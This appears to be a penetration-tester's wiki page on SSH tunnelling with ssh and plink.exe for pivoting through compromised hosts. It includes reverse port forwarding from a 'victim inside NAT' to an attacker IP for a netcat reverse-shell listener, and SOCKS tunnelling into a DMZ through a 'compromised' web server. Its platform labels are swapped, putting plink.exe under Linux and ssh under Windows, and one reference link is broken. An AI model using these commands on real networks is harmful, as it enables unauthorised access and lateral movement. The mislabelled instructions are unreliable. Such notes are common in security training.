## Goals
* Bi-directional communications
* Can use **plink.exe** in Windows as command-line ssh client at `/usr/share/windows-binaries/plink.exe`
* `plink root@abc.com`

## Local port forwarding
Access to local-PC-port, then being forward to tunnel-gateway-port of tunnel-gateway. Then, finally to <remote target port> of <remote target>
* In **Windows** restricted PC: `ssh <tunnel-gateway> -p <tunnel-gateway-port> -L <local PC port>:<remote target host>:<remote target port>`
* In **Linux** restricted PC: `plink.exe <tunnel-gateway> -P <tunnel-gateway-port> -L <local PC port>:<remote target host>:<remote target port> -N`
* Then access `localhost` with port `<local PC port>`

## Remote / Reverse port forwarding.
For reverse shell listenner
* **Windows** victim inside NAT: `ssh <remote-attacker-ip> -R <victim-binding-port-in-attacker-host>:<local-victim-host>:<local-victim-port>`
* **Linux** victim inside NAT: `plink.exe <remote-attacker-ip> -R <victim-binding-port-in-attacker-host>:<local-victim-host>:<local-victim-port> -N`
* Attacker outside NAT: `nc 127.0.0.1 <victim-binding-port-in-attacker-host>`

## Dynamic port forwarding
SSH server as remote tunnel server

### For Linux victim
To tunnel all incoming traffic to any host in the DMZ network, through the compromised SSHd-enabled web server.
* `ssh -D <local proxy port> -p <remote port> <target>`
* `plink.exe -D 1337 -p 22 SSH-attacker`
* Need [proxy chains](https://github.com/lethanhtung01011980/Notes/wiki/Proxychains)

### For Windows victim:
* `plink.exe -D <local proxy port> -P <remote port> <target> -N`
* `plink.exe -D 1337 -P 22 SSH-attacker -N`
OR
* Ref: https://www.digitalocean.com/community/tutorials/how-to-route-web-traffic-securely-without-a-vpn-using-a-socks-
tunnel
* From the Session section, add the Host Name (or IP address) of your server, and the SSH Port (typically 22)
![image](https://user-images.githubusercontent.com/55306768/71355763-a1f7cf00-25b2-11ea-8c5e-f7ea33c86930.png)
* Enter any Source port number between 1025-65536. In this example we’ve used port 1337
![image](https://user-images.githubusercontent.com/55306768/71355792-b20fae80-25b2-11ea-9852-83830cb4e197.png)

Then
* To use SOCKS
![image](https://user-images.githubusercontent.com/55306768/71356076-b25c7980-25b3-11ea-9a36-0cfe3f66078c.png)
* To enable Proxy DNS
![image](https://user-images.githubusercontent.com/55306768/71362024-69aebb80-25c7-11ea-98fc-5c81c4fa6ae3.png)

